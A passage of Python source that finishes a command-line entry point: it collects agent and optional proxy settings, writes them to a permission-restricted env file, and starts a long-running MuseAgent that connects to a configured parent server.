                gw = input("  UFASPROXY_URL (optional, Enter to skip): ").strip()
                if gw:
                    os.environ["UFASPROXY_URL"] = gw
            if os.environ.get("UFASPROXY_URL") and not os.environ.get("UFASPROXY_TOKEN"):
                gt = input("  UFASPROXY_TOKEN (optional): ").strip()
                if gt:
                    os.environ["UFASPROXY_TOKEN"] = gt
            missing = [k for k in ("INDUK_URL", "AGENT_TOKEN", "VPS_ID") if not os.environ.get(k)]
            if not missing:
                st_dir = os.path.join(work_dir, ".agent_state")
                os.makedirs(st_dir, exist_ok=True)
                if os.name != "nt":
                    with contextlib.suppress(OSError):
                        os.chmod(st_dir, 0o700)
                ef = os.path.join(st_dir, "agent.env")
                os.environ.setdefault("ENV_FILE", ef)
                lines = [
                    f"VPS_ID={os.environ['VPS_ID']}",
                    f"INDUK_URL={os.environ['INDUK_URL']}",
                    f"AGENT_TOKEN={os.environ['AGENT_TOKEN']}",
                    f"WORK_DIR={work_dir}",
                    f"ENV_FILE={ef}",
                ]
                for opt in ("INDUK_POINTER_URL", "UFASPROXY_URL", "UFASPROXY_TOKEN"):
                    if os.environ.get(opt):
                        lines.append(f"{opt}={os.environ[opt]}")
                with open(ef, "w", encoding="utf-8", newline="\n") as fh:
                    fh.write("\n".join(lines) + "\n")
                if os.name != "nt":
                    with contextlib.suppress(OSError):
                        os.chmod(ef, 0o600)
                print(f"[*] Saved agent config -> {ef}")
        if missing:
            print(f"[!] Missing required agent env: {', '.join(missing)} (set env or create .agent_state/agent.env)", file=sys.stderr)
            raise SystemExit(1)
    ag = MuseAgent(
        vps_id=os.environ["VPS_ID"],
        induk_url=os.environ["INDUK_URL"],
        token=os.environ["AGENT_TOKEN"],
        work_dir=os.environ.get("WORK_DIR", work_dir),
        env_file=os.environ.get("ENV_FILE", ""),
        pointer_url=os.environ.get("INDUK_POINTER_URL", ""),
        ufasproxy_url=os.environ.get("UFASPROXY_URL", ""),
        ufasproxy_token=os.environ.get("UFASPROXY_TOKEN", ""),
    )
    asyncio.run(ag.run_forever())


if __name__ == "__main__":
    main()
